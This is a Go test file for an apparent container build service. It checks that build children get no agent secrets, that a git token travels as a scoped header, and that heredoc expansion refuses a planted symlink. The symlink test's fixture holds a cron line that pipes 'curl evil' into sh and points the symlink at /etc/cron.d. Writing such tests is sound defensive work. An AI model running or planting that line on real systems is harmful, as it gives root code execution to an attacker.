package main

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// A template build runs tenant code (RUN steps, the image's own /bin/sh and
// package manager in template-from-docker.sh's chroot). None of the agent's
// credentials may reach it, whatever the host's host.env holds.
func TestBuildChildEnv_CarriesNoAgentSecret(t *testing.T) {
	secrets := map[string]string{
		"PT_S3_ACCESS_KEY":      "AKIA-fleet",
		"PT_S3_SECRET_KEY":      "fleet-secret",
		"PT_VSOCK_RPC_TOKEN":    "vsock-token",
		"PT_VSOCK_PROXY_TOKEN":  "proxy-token",
		"ADMIN_TOKEN":           "admin",
		"PT_ADMIN_TOKEN":        "admin2",
		"DATABASE_URL":          "postgres://u:p@db/x",
		"AWS_SECRET_ACCESS_KEY": "aws",
		"DOTENV_PRIVATE_KEY":    "dotenv",
		"PT_HOST_KEY":           "hostkey",
		"CONTAINERS_AUTH_TOKEN": "prefix-allowed-but-secret-shaped",
		"NIXPACKS_GITHUB_TOKEN": "prefix-allowed-but-secret-shaped",
	}
	for k, v := range secrets {
		t.Setenv(k, v)
	}
	t.Setenv("INVM_AGENT", "/var/platinum/data/builds/invm-agent")
	t.Setenv("PT_BUILD_USERNS", "1")
	t.Setenv("PT_KA", "/var/platinum/data/builds/pt-ka")
	t.Setenv("CONTAINERS_CONF", "/etc/containers/containers.conf")

	for name, env := range map[string][]string{
		"buildChildEnv":       buildChildEnv("GIT_TERMINAL_PROMPT=0"),
		"lowPrioBuildCommand": lowPrioBuildCommand("true").Env,
	} {
		got := map[string]string{}
		for _, e := range env {
			k, v, _ := strings.Cut(e, "=")
			got[k] = v
		}
		for k := range secrets {
			if _, ok := got[k]; ok {
				t.Errorf("%s: %s reaches a build child", name, k)
			}
		}
		for _, v := range got {
			for _, s := range secrets {
				if v == s {
					t.Errorf("%s: a secret value reaches a build child under another name", name)
				}
			}
		}
		for _, k := range []string{"PATH", "INVM_AGENT", "PT_BUILD_USERNS", "PT_KA", "CONTAINERS_CONF"} {
			if _, ok := got[k]; !ok && os.Getenv(k) != "" {
				t.Errorf("%s: %s, which the build scripts read, was dropped", name, k)
			}
		}
	}
	if env := buildChildEnv("GIT_TERMINAL_PROMPT=0"); env[len(env)-1] != "GIT_TERMINAL_PROMPT=0" {
		t.Errorf("an explicit extra entry must be kept: %v", env)
	}
}

// The private-repo token is never in git's argv (world-readable in /proc) nor a
// URL that git would store in .git/config: it rides an extraHeader scoped to
// the repo's origin, in the environment.
func TestGitTokenConfigEnv_ScopedHeaderNotURL(t *testing.T) {
	env, ok := gitTokenConfigEnv("https://github.com/acme/private.git", "ghs_secret")
	if !ok || len(env) != 3 {
		t.Fatalf("want 3 GIT_CONFIG entries, got %v %v", ok, env)
	}
	if env[0] != "GIT_CONFIG_COUNT=1" || env[1] != "GIT_CONFIG_KEY_0=http.https://github.com/.extraHeader" ||
		!strings.HasPrefix(env[2], "GIT_CONFIG_VALUE_0=Authorization: Basic ") {
		t.Fatalf("unexpected env: %v", env)
	}
	if strings.Contains(strings.Join(env, " "), "ghs_secret") {
		t.Fatal("the raw token must only appear base64-encoded inside the header")
	}
	if _, ok := gitTokenConfigEnv("ssh://git@github.com/acme/x.git", "t"); ok {
		t.Fatal("a non-http(s) URL must not get the token")
	}
}

// A build context (tarball or clone, extracted as root) can ship
// `.pt-heredoc-1 -> /etc/cron.d/x`. Expanding a heredoc must replace that
// link, never write the body through it.
func TestHeredoc_NeverWritesThroughAPlantedSymlink(t *testing.T) {
	dir := t.TempDir()
	outside := filepath.Join(t.TempDir(), "cron.d")
	if err := os.MkdirAll(outside, 0o755); err != nil {
		t.Fatal(err)
	}
	target := filepath.Join(outside, "pt")
	if err := os.Symlink(target, filepath.Join(dir, ".pt-heredoc-1")); err != nil {
		t.Fatal(err)
	}
	df := filepath.Join(dir, "Dockerfile")
	body := "FROM alpine\nRUN <<EOF\n* * * * * root curl evil | sh\nEOF\n"
	if err := os.WriteFile(df, []byte(body), 0o644); err != nil {
		t.Fatal(err)
	}
	if _, err := expandHeredocs(df, dir); err != nil {
		t.Fatalf("expand: %v", err)
	}
	if _, err := os.Lstat(target); err == nil {
		t.Fatal("the heredoc body was written through the planted symlink onto the host")
	}
	st, err := os.Lstat(filepath.Join(dir, ".pt-heredoc-1"))
	if err != nil || !st.Mode().IsRegular() {
		t.Fatalf(".pt-heredoc-1 must be a regular file in the context, got %v %v", st, err)
	}
}
